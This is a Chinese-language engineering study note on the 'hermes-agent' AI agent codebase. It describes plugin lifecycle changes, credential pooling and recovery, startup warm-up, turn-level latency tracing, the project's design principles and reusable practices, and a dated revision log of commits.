**插件生命周期收紧了一轮。** 其一，安装选择按精确 key 匹配（前缀命中会装错插件），激活需要同意，provider 读取失败按不可用处理；发布失败在启动时保持失败可见、不弄死 boot 与 cron worker。其二，新 config.yaml 的发布走独占创建加客户端 adoption 的 CAS 绑定（`hermes_cli/config.py:1822` 的 `atomic_config_write` 支持 create_only），pm 与 onboarding 共用，并补写 `_config_version`。其三，目录插件 reload 后平台 handler 工厂重新接线、旧 native handler 移除。其四，钩子新增 `on_tool_start` 非阻塞观察者（`hermes_cli/plugins_dispatch.py:44` 的注册名、`tools/calls.py:96` 的发射点）：授权后立即发射、失败不影响工具运行；钩子超时归属到拥有它的插件（`hermes_cli/plugins_dispatch.py:209`），同一回调超时后抑制重复线程堆积。其五，`approval.slash_confirm.resolve` 进插件 API 白名单（`approval/slash_confirm.py:29`），平台插件可以渲染原生"批准一次/总是/取消"卡片，飞书插件是第一个消费者（commit id: 7c3dac90ba、7b33955c41 等）。

**agent-CLI 提供方支持每 profile 池化多个登录**（commit id: 1ca3ab）。agent-CLI 类提供方（走 CLI 自带登录的提供方）此前一个 profile 只认一份登录；现在凭据池可以为每个 profile 池化多份登录，选择走池的策略（least_used 按记录平衡），每次运行时解析都记录选择、重叠的选择互相推进。边界一批批补齐：运行中的聊天不恢复或挑选其他进程已移除或停用的登录；侧任务跑在主 agent 所在的 agent-CLI 登录上；具名 profile 不借用根 profile 的登录；池内登录全部用尽时拒绝而不用 CLI 默认；签名失效的池在一天后保持拒绝；存储调和只取另一进程改动的部分、聊天的写回不放入更旧的用量计数；辅助任务的缓存客户端跟随聊天当前登录。

**首聊的启动成本付在启动时。** 网关启动后的第一次聊天此前比后续多付约 3.3 秒：首个客户端要导入 OpenAI SDK（约 1.5 秒）与它惰性导入的 chat 资源，第一条请求还要运行一次 `uname -p` 子进程填平台头缓存。启动预热（此前已预热 run_agent、工具 schema、环境检测与模型上下文）现在也调用 warm_openai_sdk()（commit id: 1323d031a0a）——实测首轮新聊天从 3859 毫秒降到 526 毫秒（热聊天两者都在约 160 毫秒）。SDK 的惰性资源导入自己还有一类死锁（commit id: 34d8a928395）：冷启动时自动标题（走 client.responses）、主回合（走 client.chat）、agent 构建（走 openai.types.chat）在不同线程首触 SDK 的不同部分，模块导入锁形成循环，CPython 给输家抛 _DeadlockError——自动标题丢标题、agent 初始化直接失败；现在首次 import openai 之后单线程一次性导入 openai.resources.chat 与 responses（此刻在共享加载器内、任何客户端还不存在，没有线程能抢先），导入失败记 debug、惰性路径照常可用。预热的位置也讲究（commit id: d827b202178）：SDK 预热此前排在必需的 schema、工具链、模型上下文检测之前，而入站就绪门在等这一整段——readiness 因此晚约 0.4 秒；现在必需检测完成后作为独立的保留 executor 任务启动，就绪路径不等它。类的发布时序随后也锁住（commit id: d12f46df3ae）：共享加载器此前先发布 openai.OpenAI 再导资源，第二个线程中途拿到类、在第一个还在导入时就建客户端；现在首次初始化在锁下串行、资源导入成功才发布类，导入失败什么都不发布、下一次调用重试。

**慢在哪里，日志里有了归属。** 网关回合的首 token 变慢此前没法从日志定位：agent.log 里只有入站行和其后的 agent 构建检查，中间静默数秒（一个 301 条消息的聊天在这里停了 9 秒）。现在每个回合携带一份 TurnTrace（单调时钟戳，挂在回合上下文里），在首个流式增量到达时输出恰好一条 INFO 行（commit id: 36112315435）：received 到 first_delta 的全部阶段（准入提交与结算、认领、入站、解析、准备、会话加载、worker 启动、agent 构建、提示词构建、HTTP 发送、响应头、首块、首个增量）都以毫秒记，另带会话加载行数、agent 是缓存还是重建、历史加载与提示词构建的耗时；时钟戳只落在既有阶段边界上，没有配置键、没有额外 I/O。模型调用一侧的 `API call #N` 行此前只有总耗时，服务商排队/prefill 与生成没法从日志拆开；现在每次流式调用在请求发送、响应头、首块、首个可见增量四个位置打戳，行尾带 `hdr= ttfb= ttft=`（commit id: 4c50a4d5e92），未流式的调用保持旧格式。"首输出"的判定随后修正为"用户看得见的第一个东西"（commit id: fcd2317521d、65183594fc9、cff2946ae20、4c57b19d89e）：计时戳此前挂在 spinner 回调上、只认文本——清洗后一无所出的内联 `<think>` 块提前结束了计时，工具优先的调用记了 ttfb 却没有 ttft，工具执行时间被折进回合表观的首 token 延迟；现在打戳点挪到各线路共用的交付接入口（清洗后真正交付的文本、附上推理面的 reasoning、工具生成开始、Codex 交付的 commentary），工具优先记 `first=tool`，仅拒绝的回复在各线路上都有首个输出戳（Chat Completions 的 delta.refusal、Anthropic 的 stop_reason=refusal、Codex 的 refusal 项、Bedrock Converse 的 content_filter 结束）。归属边界收了五条：每个尝试拥有自己的时钟，发送与响应头由统一的 opener 在尝试自己的字典上打戳，废弃尝试的迟到回调不再把戳记到下一个尝试头上（commit id: c2fd3715312、84600bdeacc）；准入声明的 trace 与恢复收进一个上下文管理器包住整行，无查看者、cron、受管三类早退不再漏恢复（commit id: 9b699c043b6）；委托的子 agent 拿不到父回合的 TurnTrace，父回合的日志行不被孩子用自己的请求时间抢走（commit id: 406fd0babd5）；已结束 agent 的时钟按线程弱引用表随它释放，池工作线程不再攥着已结束 agent 的时钟（commit id: e39b831343c）；计时与 trace 的辅助函数全部尽力而为，故障只记 DEBUG、返回中性值，绝不把异常抛进回合（commit id: 7af1ca53255）。

**凭据池的读取与恢复在同一个窗口补齐。** 其一，秘密存储成为插件的一等提供方（commit id: 35e3bb55e32、f1bdbba8814）：`register_secret_store` 声明的提供方与记忆提供方、cron 调度器同走独占加载器（同一时刻只认一个），本地读写钉在一个 profile 内——auth 合并与 guest 交接不再跨 profile，具名提供方的解析直接读声明、不回退本地文件。其二，Nous 401 的恢复学会了用同伴已轮换的键（commit id: 096f06afa5d、ac07f3a7dfb、98d15a5a23f）：一个回合的强制刷新用完之后，再遇 401 此前要干等 5/15/30 秒的退避才重读存储，而另一个进程可能早就把授权轮换好了——现在先在存储锁下重读，换上本回合没失败过的键立即重试，不发刷新请求、不等退避。边界三条：换键只发生在该行的推理地址就是 agent 正在用的那条（或白名单内的 Nous 主机）时，键不会被挪到存储行里的另一个主机；停止请求优先于恢复，用户打断后回合不再无限重试；每个回合至多两次立即采用、本回合失败过的键按指纹记下不再采用，超出就走原有的有界退避与回退。其三，网关的池槽位只通告就绪的（commit id: e6107524e33、a7658bdcd0e）：HTTP 认证并持久化认领之后槽位才开始上报，配置后端失败按脱敏关闭路径处理，重启沿用认领时的上报地址。其四，回合的凭据解析不占事件循环（commit id: 617e5877358、ca074829804）：卫生预检与压缩路径的解析挪进工作线程——此前在网关事件循环上同步读 auth 存储锁、配置与凭据池，Nous 还要新建一个 TLS 客户端；预检曾把解析结果停靠给回合工作线程复用，四轮评审各找出一个必须跟踪的输入，这个启发式被整体放弃，工作线程按主线同一套逻辑自己解析，热的 Nous 查询约 0.16 毫秒，不值得缓存。

## 设计原则

把散在各处的规矩收在一起，这个项目反复出现的原则有十条。

**一、提示词缓存神圣。** 会话期间系统提示词逐字节稳定是最高不变量，压缩是唯一例外。所有便利功能先过这道审查：你注入的每个字符，用户都在用真金白银付它的缓存失效。

**二、核心是窄腰，能力在边缘。** 工具清单每次请求都全量发送，加一个核心工具是全用户共同买单。新能力加在哪一层按梯子选（官方叫 Footprint Ladder）：先扩展现有代码；不行就 CLI 命令加技能；需要结构化参数且依赖前置配置的做成按条件出现的工具；第三方和个性化的做插件；通用工具类需求接 MCP 服务器（Model Context Protocol，工具接入的开放协议）；核心工具是最后手段。产品面（平台、服务商、桌面功能）扩张得很激进，克制只针对核心——边缘大方，腰部节俭。

**三、扩展而不复制。** 同类需求出现三次以上（记忆后端、服务商、通知渠道），就设计一个抽象接口加一个编排者，把现有内置实现包装成第一个提供者，让竞争的 PR 变成它上面的插件。

**四、用户明确指定的值原样保留。** 系统可以建议，不能替用户"纠错"，模糊纠正出过真实事故。

**五、先归一化，再匹配。** 格式不统一的比较必然失败；ARN 白名单、模型 ID、平台路径都是这一条的应用。

**六、失败策略看场景定。** 记忆提供者出错只记日志不挡对话（记忆是增益，不是主干）；多路复用下的密钥读取读不到就报错（静默串味比失败严重得多）。同一个仓库里，两种策略各守各的边界。

**七、不假装操作系统。** 平台相关的行为就在那个平台上测，用 `windows_only` 这类标记让各平台跑各自的测试子集；还有一条专门的 Windows 端到端通道，在真实 Windows 机器上跑真实进程，拒绝用补丁模拟。

**八、测行为契约，不测数据快照。** 禁止"断言模型目录里有某个具体型号"这类测试（目录天天更新，测试天天红），要求断言两份数据之间的关系（"目录里每个模型都有上下文长度条目"）。也禁止测试读源码文本——那测的是代码形状，不是行为。

**九、修 bug 先验证前提。** 项目明文要求：修复前在当前主干上复现症状、指出出错的那一行、说明修复如何改变那一行的行为。最常见的关单理由不是"修得差"，而是"前提错了"——把有意的设计当成缺陷，或理由根本不符合代码的实际运行路径。拿不准时，问一句比硬修便宜。

**十、profile 隔离是设计，不是未完成。** 配置不继承、密钥不共享、任务不混跑，想从默认配置起步用克隆参数。把"看起来像缺失"的边界写进文档，省掉一类注定被拒绝的 PR。

## 可复用的做法

以下是可以直接搬去自己项目的做法：

- **大文件拆成入口文件加主题兄弟文件**，找代码用 grep 按主题定位，不为读代码先啃三千行入口。
- **把不变量写进 AGENTS.md 当评审透镜**。"提示词缓存神圣""角色严格交替"不是注释，是每次改动的检查清单，人和 AI 贡献者共用同一份。
- **安全改动用离线评估脚本留凭证**：同一脚本跑改前改后，输出对比；危险路径用假靶子替代真执行；拦截类功能把绕过手法列成清单逐个试。
- **共享文件三件套**：原子写入防半成品、跨进程锁防写坏、锁不可用时降级而不是瘫痪。
- **指纹缓存**：用（路径、修改时间、大小）这类 1 毫秒级检查，挡住 10 毫秒级以上的重复解析。
- **单工作线程串行化后台写**：保证先来先写、不阻塞主对话；关闭时有界等待，超时后明确报告丢弃了什么。
- **用使用遥测驱动生命周期**：技能的活跃、过时、归档由真实使用数据推动，而不是人工清理；归档可恢复，删除永不自动执行。
- **配置分家**：`.env` 只放密钥，行为设置一律进 `config.yaml`，避免密钥文件变成第二个配置入口。
- **修复整类问题**：报错的是 A 路径，就检查 B、C、D 路径有没有同样的坑，一次修干净，每条修复配一两条断言行为契约的测试。
- **符号搬家，文档同 PR 修**：移动一个函数或模块时，同一 PR 里扫掉文档、技能、各处 AGENTS.md 里的旧路径引用。项目实测一次大重构让 23 个文档文件过期，此后把这写成了规矩。
- **报错信息写清下一步**：拒绝安装时告诉用户可以只读查看、可以让作者修、哪些情况有 force 通道；日志里写明哪个配置键挡了它。
- **延迟导入分清动机**：为启动速度做的延迟加载和为可测试性做的延迟导入，价值不同，都值得有意为之而不是顺手为之。

## 修订记录

- 2026-09-21 初版：基于 commit `0f02b4d434`（2026-09-21 时点的主干）完整成文。此前 11 天按日学习日志（存于 `notes/archive/hermes-agent.md`）的内容已全部吸收进本文相应章节。
- 2026-09-23 基于 commit 28aceb3451 补充：MCP 服务器启用开关的解析统一为一个共享读取器（此前四个解析器读法不一致）；另见安装引导 profile 改由后端生成、按角色查找（机制仍在演进，未写入正文）。
- 2026-09-24 基于 commit f6b17351a4 补充：工具清单新增字节级固定（pin）机制——会话内多通道（TUI/oneshot/网关）清单逐字节一致以保前缀缓存，固定以生成它的代码身份为键，跨代码带入的工具再过一次工具选择与 schema 校验。
- 2026-09-29 基于 commit 7154128fe1 补充：会话存储新增消息身份机制（schema v31）——每条消息持久 message_uid、工具调用按出现发 uid、合并吸收留见证、有界切片回填；架构表兄弟文件数更正为 30。
- 2026-10-04 基于 commit 158fd638da 补充：插件系统新增可选进程隔离（plugins.isolation: host）——非内置插件进按 profile 按需启动的宿主进程、跨进程远程代理与可重入回调、导入路径路由或拒绝、宿主崩溃带插件有界重启、默认仍进程内。
- 2026-10-11 基于 commit 334c7dee98 补充：插件凭据请求改由核心代发——credentialed_provider_request() 统一解析 Codex 订阅凭据（锁定刷新、按 profile 隔离、只发 chatgpt.com/api.openai.com 且不跟随重定向），插件须声明 requires_auth 并在安装与目录重固定时展示或征得同意，根因是 Codex 一次性刷新令牌被插件的第二个刷新器竞争会吊销整个令牌族；会话中途生效的技能经缓存前缀后的一次性增量提示到达模型（available_skills 索引逐字节复用、不重建提示词）。
- 2026-10-14 基于 commit e06df9c2 补充：连接器文件传输线、返回文件存 <home>/downloads/connect…、连接器 execute 改为每请求单调用、模型目录新增 Gemini 4 Argon、新增 machine.facts RPC、桌面端首次运行引导。
- 2026-10-17 基于 commit 34cb4f8873 补充：sessions.auto_prune 默认改回 false，磁盘告急时各入口一次性询问加 /autoprune 命令；网关路由身份归总为 ROUTE_BOUND_KEYS 单一清单；插件目录新增 Nous verified 信任档与大批条目（devkit Scratchpad、kanban-graph 等）；/loop 获带倒计时的常驻行；NVIDIA NIM 默认列表加入 nemotron、模型选择器置顶精选列表；0.22.2 前向移植。
- 2026-10-20 基于 commit 9cb34e9e28 补充：插件 OAuth 客户端托管泛化——插件在 plugin.yaml 用 oauth: 声明第三方客户端（Google/Microsoft/Notion 等），hermes auth 子命令走 PKCE 登录、授权按插件 key 存 profile 的 auth.json，声明指纹（token URL/主机/scope/客户端变量）变更即回到未登录，client secret 每次请求前现读；授权主机变更进目录重固定的同意差异；桌面端工具调用后朗读最终回复。
- 2026-10-21 基于 commit d324d7ce5d 补充：Bedrock Converse 推理回放策略（signed/strip/unsigned/issuer 四策略表、bedrock.native_assistant 签发印章、被别的模型签发的回合不原样重放；issuer 策略单开的理由是 strip 会让纯 GPT 会话每回合 miss 缓存）；就地压缩的摘要载体在恢复、导出与转录列表里只显示一次；终端环境提供者新增 default_cwd（含不在宿主展开的 `~`）与 supports_streams 两个可选项。
- 2026-10-22 基于 commit 55ee4acdd8 补充：MCP 服务器按工具声明花费、连接器结果的数据用途要求、FTS 虚表布局按代登记、网关 --replace 所有权证明不了时同步写 start…。
- 2026-10-23 基于 commit 70fd476dd3 补充：委托路由可插拔（delegation.backend 选提供方、delegation.backends.<名> 放各自设置；核心保留 subagent 生命周期，提供方只答路由；profile 路由让子任务以另一档案身份跑而转录留在发起会话的库；默认策略本身是插件；后端不可用整体拒绝不退回默认；拒绝按任务计；/delegation 会话级切换）。
- 2026-10-24 基于 commit c421c930fe 补充：/delegation 命令已实现且语义反转——会话级后端覆盖…、终端后端用 uses_host_filesystem 声明文…、浏览器控制收敛。
- 2026-10-25 基于 commit c75a48b50b 补充：cron 任务的 MCP 允许清单收紧（toolset 名与裸名两种写法等价、配置但禁用的服务器也计入用户选择，不再保底并集所有已启用服务器——此前一个只点一个服务器的任务实际拿到全部）；计划内重启标记收进 restart_notice.py 唯一写入方（Windows CLI 在老进程消失后、新进程启动前盖章，修复 Windows 无 SIGUSR1 导致重启通知整批丢失）。本轮区间其余提交为插件目录（plugin-catalog）的收录与版本固定，不涉及机制，未写入正文。
- 2026-10-26 基于 commit f219708926 补充：无路由的存储聊天只读打开、导入器改走 session.mutate、新导入可续写）、无人查看会话宽限收尾、vault 主密钥可选存 OS 钥匙串、插件钩子新能力 hold_stream=True、网关开始伺服 Webapp、定时器 tick 的 worktree 清扫串行化、桌面群聊预览下载按连接限额。
- 2026-10-26 基于 commit f219708926 补充：Agent 循环节新增端到端流程图（含压缩触发、空响应恢复梯子、/steer 插入位置；内容取自正文已有机制，不引入新事实）。
- 2026-10-27 基于 commit c714c42431 补充：可选的预备压缩、下次阈值压缩按"边界未变、不晚于新切点、间隔消息装得进一个尾…、运行中的尝试会被等待而非重写、ConfigBackend 接入口、文件拷贝工具先问 supports_file_tooling、GitHub Copilot 从核心移除、改为 labs 插…、插件提供方缺凭据的引导接入口、Webapp 档案管理群修复等。
- 2026-10-28 基于 commit 1733a4a653 补充：事件循环阻塞治理群、回合执行器改停泊线程复用、重用线程按新线程标准清空状态 #1…、启动时离开循环打开各 profile 的 state.db、dashboard 文件、恢复活会话不再等 SessionStore 锁）、文件缓存新鲜度判据、冻结配置 worker 不开 config.yaml、"最近…、stat 成功读不了的文件缓存键退化必不命中等。
- 2026-10-29 基于 commit 0c74cc682d 补充：远端配置后端已实现、ConfigBackend 段按现状改写）、聊天换会话后旧会话脱离而非只读、手动 /compress 走配置的上下文引擎、元信息块"笔记基准"自 c714c42431 补齐到当前基准、kanban 丢失 worker 恢复群、cron 手动运行是额外触发不是定时那次、群聊 standalone 后端转发网关服务的每个 room…等。
- 2026-10-30 基于 commit 088f657ecf 补充：refresh-prompts 让继续中的会话显式采用更新后…、cron 追赶窗口可按任务用 grace_minutes 覆…、浏览器 harness 守护进程的命令内所有权检查、桌面 b…、桌面侧栏按 profile 分组显示空 profile、WhatsApp 投递、Desktop/Webapp/dashboard 安装源限制…、插件目录新增约二十个社区插件条目。
- 2026-10-31 基于 commit 6bb377a51d 补充：导入配置模块零副作用、远端后端凭据解析出抓取锁且锁内不打日志、日志脱敏只读内存策略…、cron 到点次补跑的优先级链、本地模型服务器宕机类型化、浏览器通知三层、无人查看会话的空闲检查先解析目标再开读、不嵌套读上下文、键位按窗口类型解析。
- 2026-11-01 基于 commit c419cf7c86 补充：群聊沉默豁免组、按服务中的档案解析配置、顶层平台块两种写法都读、查找失败退回…、沉默决定作回执绑定活跃回合令牌、Telegram 首次算 group_reply_expec…、原始 CDP 工具接上私网防线、事件循环治理续篇、密钥缓存、Windows 检出锁检测不再每次泄漏一个 ctypes 类…等。
- 2026-11-02 基于 commit 9a56be3d86 补充：pre_llm_call 钩子可否决回合、审批显示防线、审批卡片做出决定后保留完整请求、流式响应总时长上限 agent.stream_max_lif…、后台完成通知只折叠队尾合成一个回合、复盘提示词加"只存有据可查的事实"规则、/model reset 清会话级覆盖保留历史、hermes update 不再把默认 profile…等。
- 2026-11-03 基于 commit b1ab4e287a 补充：check_fn 判定、正文工具清单段后扩一段、Daybreak 开关、Slack 线程未回应回复的 opt-in 静默 threa…、relay 媒体确认三修、TUI 通知暂存区 notification_park、MCP stdio 子进程环境固定当前 profile…、每个插件 socket 都过 PluginApiWebSoc…等。
- 2026-11-04 基于 commit 2bf5fc9a97 补充：Bot Mode 群聊房间引擎、cron 投递进房间、成员状态带开始时间/当前工具/末帧时间、变体选择符不跟 emoji 也标记、检查跑 NFKC 折叠前…、一条规则批准不再掩盖其他内容级威胁、回合媒体收集每档案一个队列收集器、回复先投递、Team Gateway 共享机器人唯一入口、实例签发 /l…、pm 三修等。
- 2026-11-05 基于 commit ed1afb082e 补充：终端内联图像线、Bot Mode 协作契约 v3、dashboard 拒绝浏览器判定为他页发起的 cookie…、技能缓存扫描按来源信任级别变化重扫、ACP 会话级 service-tier 选择器、编辑器重载…、Web Access Start 生命周期五修、桌面 tool_call_id 复用边界五修、gateway SessionActor 改名等（115 条提交）。
- 2026-11-07 基于 commit 6b21d0564d 补充：记忆 provider 接口走向统一、安全拒绝回合保留仅供显示、日志脱敏扩展、Windows/管道审批加固、MCP 准入卡、受管键拒绝共享所有者写入、dashboard 会话令牌头 X-Hermes-Sessi…、检查点配套等（993 条提交）。
- 2026-11-08 基于 commit 04846730f3 补充：记忆 provider 接口加 previous_messa…、Vault 浏览器真实 profile 登录源、会话免 attach 读取、CJK FTS5 分词器整体移除、Webapp 跨网关收敛为共享连接存储加转发代理、群聊全面 gateway 化、gateway 协议小扩容、插件 API redact 公共化等（387 条提交）。
- 2026-11-09 基于 commit 4e4cf69d9b7 补充：实质主题如下）：路由判定随路由走、aux 决策统一走 classify_api_error 、网关启动期限看 CPU 进展、curator post_curator_run 钩子、MCP 工具元数据清理链路六处、clarify 渲染、desktop 安装状态族 8处、WhatsApp passkey 配对修复群 10处等（610 条提交）。
- 2026-11-10 基于 commit e0f07847b8f 补充：on_session_open 钩子、审批卡生来 Deny-only、systemd Type=notify 启动期限按次级 pr…、Claude Fable/Mythos 5.2 进定价、认证判定尊重 should_fallback=False、ProviderProfile.forwards_max_t…、提供方插件停用集合记忆、空响应恢复提醒 request-local等（1251 条提交）。
- 2026-11-16 基于 commit 4162ecf11f 补充：提示词缓存时钟、OpenAI 覆盖刷新规则、Scope 体系、owner/role 、委托子任务跨重启可续、已完成子任务续谈、持久认领唯一门、delegation.auto_resume 父会话优先每记…等（7714 条提交）。
- 2026-11-17 基于 commit 081e8d9b75 补充：审批"先写后跑"识别大修、Settings ▸ Backup & Transfer 、会话标题、utils.py 拆 utils 包、流式密钥拦截两笔、Desktop 流式显示、未登录 Nous Portal 回 409 而非 401、被动更新检查的 git ls-remote 随 CLI 退出等（165 条提交）。
- 2026-11-18 基于 commit 3f5a11f624 补充：委托记录全套动词上 SQLite、会话存储层重构为 persistence/core 接口加…、schema 33 加 prompt_cache_clock…、session_rules 包抽出、holder 加固十二处、存储过程十二处、cwd 容错铺满执行面、模型回退通知九处等（803 条提交）。
- 2026-11-19 基于 commit 31ce88f86e 补充：提示词缓存收进单一生命周期控制器 warm x3→压缩→wa…、cache_ttl 默认 auto、工具轮保温常开、过期前压缩、proactive prune 默认开、FTS rank 损坏索引级圈住、审批回执恢复批修复、GPT-6.2 Astra/Sol/Fast 进目录等（209 条提交）。
- 2026-11-20 基于 commit 6edac63499 补充：keep-alive 重放跳过 effort 折算 thin…、工具结果裁剪归档七处、vault 自动登录填充安全重构 45处、审批 glob 建议只按会批准的命令计功、终端会话快照密钥管道交接八处、survivor 工具恢复三处、computer-use 随 Cua 0.52 适配五处、GPT-6.2 Astra/Sol 上架等（718 条提交）。
- 2026-11-21 基于 commit 242315ce57 补充：受管作用域配置到达安全判定五处、暂停回复、skill_view 去重按 digest 、技能索引描述宽度配置化三处、Gemini 4 、cron 抑制会话行清理两笔、插件配置终端编辑四处、网关本地启动恢复五处等（216 条提交）。
- 2026-11-22 基于 commit 7345f81a3b 补充：后端迁移引擎、网关状态上报、工具结果预览头尾三段、记忆 provider 钩子的独立宿主、Nous 视觉能力查询三处、Telegram 常量读取、profile 删除墓碑八处、离线 AppImage 沙箱检查放行内核默认创建的 down…等（273 条提交）。
- 2026-11-23 基于 commit 0f602c5f6f 补充：看板卡片模型预检十八处、静默标记规范化、缓存路由学习表的目录价格、profile 克隆登录来源、macOS 公证凭据预检六处、桌面端群聊记录统一投影、工作目录恢复不再 strip 尾部空格（392 条提交）。
- 2026-11-24 基于 commit b98c388a88 补充：迁移可接管服务之外的网关、凭据只走请求头、文件夹、客户端身份、commit 构建声明标签流阈值二十五处、会话列表发现屏障按刷新请求、桌面 GPU 渲染的 SSH 判定限定在 Linux（145 条提交）。
- 2026-11-25 基于 commit 51596aba34 补充：Solstice 推理搬进无状态 Interactions API（按模型思考档位）、doctor 的 PATH 检查按 shell 词法重写约 25笔、.env 整行改写十笔、cron.plugin_api 调度口、插件读会话来源与沉默判定与提示钩子、stable/canary 发布渠道边界、标题生成失败告警（419 条提交，插件目录数据条目按既有口径不计入）。
- 2026-11-30 基于 commit 64a0dbbced 补充：插件 API 宿主侧线程插件与 fork 授权收紧与中途 slash 命令、agent-CLI 登录池化、on_tool 脱敏副本、分离 fork 审批先拒（1489 条提交，插件目录数据条目按既有口径不计，revert 2 笔不计）。
- 2026-12-01 基于 commit aeef5e8768 补充：高负载事件循环卸载一轮（worker 认领验证、收据取消读、profile 作用域构建、元数据单行无锁写入、关机 spool 免查询）、worker 消息写入分层恢复与 finish_reason=interrupted、重复成功工具调用防护（剥标识符的结果指纹、六类豁免、多模态安全追加）、待办快照封闭块与新回合压缩等待、初始化期回退完整接管运行时（原生客户端/超时/缓存策略/凭据池归属校验）、凭据池 429 首次即轮换与 OAuth 401 四重保护、JSON 媒体工具只认结构化字段、WhatsApp 身份别名跟接收桥、restart-safe worker 交接归属（adopted_by 认领接管与锁冲突退避）、桌面网页定时任务收件箱与就地续聊（871 条提交，插件目录数据条目按既有口径不计）。
- 2026-12-05 基于 commit f9af83d66f 补充：MCP 子系统整体重写（内置目录退役、MCPRuntimeStore、trust 二值 fail-closed、auto 协议协商、OSV 批量预检、mTLS 归一、hermes mcp CLI）、hermes serve 会话中继、依赖世代退役与空闲重启（退出码 75）、循环守卫统一 steer、摘要说用户的语言、403 七路判决链、凭据池冷却按种类细分与 warmer 续期、Claude OAuth 刷新保留订阅元数据、空闲上下文表离线解析、路由表差量保存、completion walk 所有权证明、delegation v35 标记重绑、供应商内容策略拒绝剔除上下文、sudo 密码闭环、凭证旗标边界收紧、审批引号词变体、无人值守回合起源与远端仓库写入防护、bot hold 断开互答循环、WhatsApp 解密健康与构建号钉住、cron 幂等豁免、systemd 瞬态 scope、PKCE 登录单引擎、MCP park 唤醒、tool_call 信封解析收敛、launch-supplied 归属、loaded_modules 重绑（2965 条提交，插件目录数据条目按既有口径不计，分隔符修复管道两笔被后续裁撤按最终态计）。
- 2026-12-07 基于 commit 61898f28d3 补充：更新与桌面控制的取消/强制/提交原子门、会话侧栏按 profile 增量通知与消息游标分页、空闲聊天提前到缓存过期前压缩并发布 usage 帧、MCP 停放工具按需复活与 HTTP 崩溃重连竞态修复、Webapp 通知改走 Service Worker、serve/dashboard 聊天默认进网关（display 票据随中继）、force=True 也跑危险命令硬底线、SSH 连接默认挂宿主网关与 renameat2 原子改名、ty/tsrs 原生 LSP 检查器、托管群聊成员编辑、宿主可调用对象跨进程引用（obj_invoke/host_invoke）、Codex 900K 选项改账号目录驱动、会话目录记录键统一、被删 worktree 原地重建、桌面设置页搜索一批（1363 条提交）。
- 2026-12-08 基于 commit c6cb6ebd52 补充：WS 派发泳道与 60 秒看门狗、client.hello 折叠重连握手、keepalive 两击协议、SessionRelay 拨号并发加固、sessions-only 网关模式、Hermes Cloud machines 包、凭据池轮换下回退链重排、MCP outputSchema 降级与 TS SDK 会话门重连与 OAuth 存储读失败不登出、每模型 reasoning_efforts 声明、读池用量计数与慢搜索许可、脱敏数字凭据与 URL 词组 slug 豁免、approvals suggest 挖掘放行提议、goal gate 冻结受检文件、cron 一次性时间戳按任务时区、PTY 写入按行规程回放、后台保持运行默认开启（824 条提交）。
- 2026-12-10 基于 commit 4c51066705 补充：device="user" 远程设备授权全链路（声明、粘性路由、同意卡、DeviceEnvironment）、无人值守 git 调用的仓库配置中和与门控二进制、消息 @ 引用只认发送者文本与全角中和、四条凭据传输与环境清洗防线、审批 deny 规则读取失败 fail-closed 与 Allow-once 收紧、dashboard 会话令牌一次性启动链接、凭据池按配置条目归属隔离与 relay_aware_catalog、空闲上下文窗口读数只为确知路由给出、MCP configured-client 的 issuer 绑定与 InputRequiredResult、插件精确选择与发布 CAS 与 on_tool_start 钩子与 slash_confirm 白名单、技能 symlink 安全编辑与 sync-back 出处携带、worktree 孤儿分支按属主回收、Vercel Sandbox 多 profile 归属、hermes cloud transfer、config.yaml last-good 三级恢复与 dotenv_parser 收敛、SessionStore 条带锁与代数栅栏与栅栏持久化、state.db 长读旁路通道与按文件读槽、网关退出最后期限、连接级 presence 与 active_clients、压缩回复锚细化与摘要服务器故障中止、命令目录 stale-while-revalidate 与 skills watcher 占空比、/steer 票据化结算与三条投递点、cron 静默回合不进记忆与失败分诊与 Bot Chat 停放、看板停靠唤醒与 worker 进程指纹、profile 退休守卫（1382 条提交，插件目录数据条目按既有口径不计）。
- 2026-12-13 基于 commit bebda65f46 补充：预备压缩默认开（候选摘要存会话行跨聊天存活、手动与卫生压缩拼接、would_grow 守卫、Stop 不安排）、Codex OAuth 原生 checkpoints 压缩、one-shot 等自己的后台完成与结果存活、reasoning 档位 400 学习路由档位表、ConfigStore 分层读取统一、SessionStore _load_lock 与回退调和、MCP manage_connections 统一安装、插件安装能力显式同意、cron 脚本读取独立子进程 fail closed、webhook 投递身份从签名内容构造、Slack 排队 slash 私有车道、A2A context 归属判定、relay 失败回复重放、SDK 重定向拒绝与 execute_code 环境扣留与 proxy 令牌纪律、api_server 回合并入 unattended_mode、Docker cwd 挂载守卫、FileLedger 纯协调器、scale-to-zero 挂起核算脱离工作、systemd unit 迁移可渲染性、Windows 换启动方式前盘点启动器、pm 依赖波次并发、密封包迁移启动器修复界限（2560 条提交，插件目录数据条目按既有口径不计，revert 一条不计）。
- 2026-12-14 基于 commit 5bbe43864e 补充：延迟关键存储路径改走 store 自有线程池（附着/准入/认领/恢复/持久化与共享池分离）、ConfigStore 跨进程文件锁与 no-op 跳过与 expected_version CAS 与 TUI 全量迁移、手动 /compress 走 Responses 原生 compaction_trigger（含 would_grow 豁免与流式状态硬化）、附件暂存按受限 profile 隔离规则与消息通道绝对引用、外部 CLI 提供方登录归属（serves_cli_logins 与应用内 login_args 中转通道与多账号 login_dir）、模型目录改按打开刷新（删 20 分钟定时器）、插件自动更新默认开并带逐插件通知、require_https_downloads 退出纯 HTTP 镜像、免费层试用封顶语义与剩余消息倒计时（215 条提交）。
- 2026-12-15 基于 commit 023cbfb9ad5 补充：ssh 远端关机命令识别七处、回合级 TurnTrace 与 API call 行 hdr/ttfb/ttft/first 全线路打戳、凭据池（秘密存储提供方、Nous 401 同伴键即时采用、池槽位就绪通告、凭据解析离事件循环）、ws 并发读泳道按纯投影重划与首 token 即刷、技能索引每回合核对降本与 skill_view 整技能交付、goal 回合 budget 250 与 /goal continue、interval loop tick 认领归属、config 迁移声明式效果与跨进程锁、恢复重放读取行索引与磁盘满回复未保存可见、磁盘满紧急储备与 worktree 空间门、插件依赖启动后采用、OpenAI SDK 启动预热与死锁预防、大 profile 会话窗口差分与变更日志、git 检测与项目树扫描性能、kanban 派发上限收拢、slash 权限键折叠与 /reload mcp 走网关处理器、in-band follow-up 段封存、GPT-6.3 Astra 原生音频与 GPT-Live on Nous（410 条提交）。
